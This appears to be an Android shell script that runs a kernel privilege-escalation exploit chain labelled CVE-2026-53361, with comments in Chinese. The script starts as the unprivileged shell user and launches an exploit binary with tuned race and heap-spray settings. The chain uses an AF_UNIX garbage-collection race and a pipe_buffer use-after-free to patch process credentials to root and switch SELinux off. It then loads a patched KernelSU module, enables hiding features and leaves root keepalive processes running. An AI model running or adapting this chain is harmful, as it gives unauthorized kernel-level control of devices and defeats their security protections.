#!/system/bin/sh
# ============================================================
# CVE-2026-53361 提权链（AF_UNIX GC 失步 → pipe_buffers UAF → cred 直改）
#
# exp53361 --handoff 单文件完成：
#   AF_UNIX GC gc_in_progress 失步 + MSG_PEEK/scm_fp_list 竞态 → 管道/文件 UAF
#   → pipe_buffers order-2 UAF → unix socket fragment ↔ pipe_buffer 任意物理读写
#   → tracefs 捕获当前 cred → 直接 patch cred（uid=0 + 全 caps）
#   → 物理写 selinux_state.enforcing 1→0 → ko_patch → 部署 /data/adb/ksud 与模块
#   → finit_module(allow_shell=1) → 恢复 enforcing=1 → 退出
#
# 与 53362 不同：成功后保留 2 个 root keepalive 子进程持有 undercount 的 fd，
# 主进程退出即返回；reboot 清理 keepalive。
# 若在释放管道（Step7）之后失败（Step9 轮转未命中等），本次开机不能再试，
# 脚本会写 REBOOT_REQUIRED=1（cve53361.done），必须重启后再跑。
#
# 用 chain.sh 从 shell(uid2000) 身份调用：cve53361-run.sh <manager_pkg> <backend>
# ============================================================
set -u
D=/data/local/tmp
KSU=$D/winpad-ksu
CH=$D/winpad-hb/cve53361
BIN=$CH/exp53361
LOG=$D/cve53361.log
DONE=$D/cve53361.done
KERNEL=$(uname -r)
MGR_PKG=${1:-}
BACKEND=${2:-ksu}
MAX_WAIT=${MAX_WAIT:-420}

say() { echo "[53361] $*"; }
fail() { say "$*"; echo "FLOW_RESULT=FAIL"; exit 1; }
reboot_required() {
  say "$*"
  echo "REBOOT_REQUIRED=1" > "$DONE"
  say "本次开机不能再试：请重启设备后再跑 53361（重启后恢复正常，重新提权即可）"
  echo "FLOW_RESULT=FAIL"
  exit 2
}

rm -f "$DONE"
# 本链要求干净 boot：selinux_state 初始 enforcing=1，且不能已有 kernelsu。
if grep -Eq '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null; then
  fail "KernelSU 已加载，请重启到干净 boot 后再跑（本链需要 initial enforcing=1 与干净的 AF_UNIX GC 状态）"
fi
[ "$(getenforce 2>/dev/null)" = "Enforcing" ] || fail "SELinux 非 Enforcing（当前 $(getenforce 2>/dev/null)），请重启后再跑"

[ -x "$BIN" ] || fail "套件不完整：缺少 exp53361"
[ -r "$KSU/ksu-template.ko" ] || fail "套件不完整：缺少 ksu-template.ko"
[ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
[ -x "$KSU/ksud" ] || fail "套件不完整：缺少 ksud"
[ -r "$KSU/syms.txt" ] || fail "套件不完整：缺少 syms.txt"

say "内核 $KERNEL"
say "管理器后端：${MGR_PKG:-unknown}（$BACKEND）"
say "起点：$(id 2>/dev/null | tr '\n' ' ')"
say "SELinux=$(getenforce 2>/dev/null)；kernelsu=未加载"
rm -f "$LOG" "$D/cve53361_kopatch.log"

say "运行 exp53361 --handoff（uid2000 起点；未命中自动重试；成功后 ~2 秒完成 ko_patch+finit_module）"
cd "$D" || fail "cd $D 失败"
setsid env \
  UNX_SYNC_RACE=1 UNX_UNDER_EOF=1 UNX_DUMMY=5000 UNX_SWEEP_MB=64 \
  UNX_SPRAY_CPUS=0,2,3,4,5,6,7 UNX_SPRAY_PAIRS=8 UNX_SPRAY_PAUSE=10000 \
  UNX_SPRAY_DUR=60000000 UNX_SYNC_BURST_N=60000 UNX_SYNC_BURST_AT=600000 \
  UNX_SYNC_BURST_OFF=3000 UNX_SYNC_BURST_RECV_DELAY=30000 \
  UNX_SYNC_SPRAY_AT=600000 UNX_MAX_ATTEMPTS=300 UNX_TRACE_CPU=3 \
  "$BIN" --handoff >"$LOG" 2>&1 </dev/null &
PID=$!

STATE=timeout
j=0
while [ "$j" -lt "$MAX_WAIT" ]; do
  if grep -q '^\[MAIN\] attempt child exited 0' "$LOG" 2>/dev/null; then STATE=ok; break; fi
  if grep -q '^\[MAIN\] chain lost after' "$LOG" 2>/dev/null; then STATE=lost; break; fi
  if ! kill -0 "$PID" 2>/dev/null; then
    if grep -q '^\[MAIN\] attempt child exited 0' "$LOG" 2>/dev/null; then STATE=ok; else STATE=exited; fi
    break
  fi
  sleep 1
  j=$((j + 1))
done
wait "$PID" 2>/dev/null
RC=$?
say "exp53361 exit=$RC state=$STATE waited=${j}s"
grep -E '^\[LEAK\] pipe|^\[REF\] senders|^\[STEP9\]|\[CRED\] (captured|cred patch done)|\[ROOT\]|^\[HANDOFF\]|^\[MAIN\] (attempt|undercount|no undercount|chain lost)' "$LOG" 2>/dev/null | tail -n 30 | sed 's/^/    /'
[ -s "$D/cve53361_kopatch.log" ] && say "ko_patch: $(cat "$D/cve53361_kopatch.log" 2>/dev/null)"

if [ "$STATE" = "timeout" ]; then
  reboot_required "等待 exp53361 超时（${MAX_WAIT}s）：本次开机可能残留 parked 子进程与已释放的 slab 对象"
fi
if [ "$STATE" = "lost" ] || grep -qE '^\[STEP9\] (rotation failed|post-free failure)|^\[MAIN\] chain lost|^\[MAIN\] attempt parked' "$LOG" 2>/dev/null; then
  reboot_required "释放管道后的 Step9/轮转失败（或 handoff 失败）：本次开机已不能安全重试"
fi
if ! grep -q '^\[MAIN\] attempt child exited 0' "$LOG" 2>/dev/null; then
  fail "exp53361 未完成提权（exit=$RC state=$STATE；见日志 $LOG）"
fi

if ! grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
  fail "KernelSU 模块未加载（见日志 $LOG）"
fi
say "KernelSU 已加载：$(grep '^kernelsu ' /proc/modules)"

say "收尾：ksud install / 特性开关"
/system/bin/su -c "$KSU/ksud install" >/dev/null 2>&1 || say "ksud install 返回非 0（继续）"
for kv in "su_compat=1" "kernel_umount=1" "selinux_hide=1" "adb_root=0"; do
  k=${kv%%=*}
  v=${kv#*=}
  /system/bin/su -c "/data/adb/ksud feature set $k $v" >/dev/null 2>&1
done

ENF=$(getenforce 2>/dev/null)
if [ "$ENF" != "Enforcing" ]; then
  /system/bin/su -c "setenforce 1" >/dev/null 2>&1
fi
say "SELinux=$(getenforce 2>/dev/null)"

SU_OUT=$(/system/bin/su -c 'id; cat /proc/self/status | grep -E "^(Uid|CapEff)"; cat /proc/self/attr/current; /data/adb/ksud -V' 2>/dev/null)
SU_OK=0
echo "$SU_OUT" | grep -q 'uid=0' && SU_OK=1
say "SU_OK=$SU_OK"
if [ "$SU_OK" = "1" ]; then
  say "su 验证通过："
  echo "$SU_OUT" | sed 's/^/    /'
  say "临时 Root：重启后失效；禁止执行 ksud unload"
  say "已保留 2 个 root keepalive 进程（exp53361）；重启即清理"
  echo "FLOW_RESULT=OK"
  exit 0
fi
say "su 验证失败（模块已加载但 su -c id 未返回 uid=0）"
echo "FLOW_RESULT=FAIL"
exit 2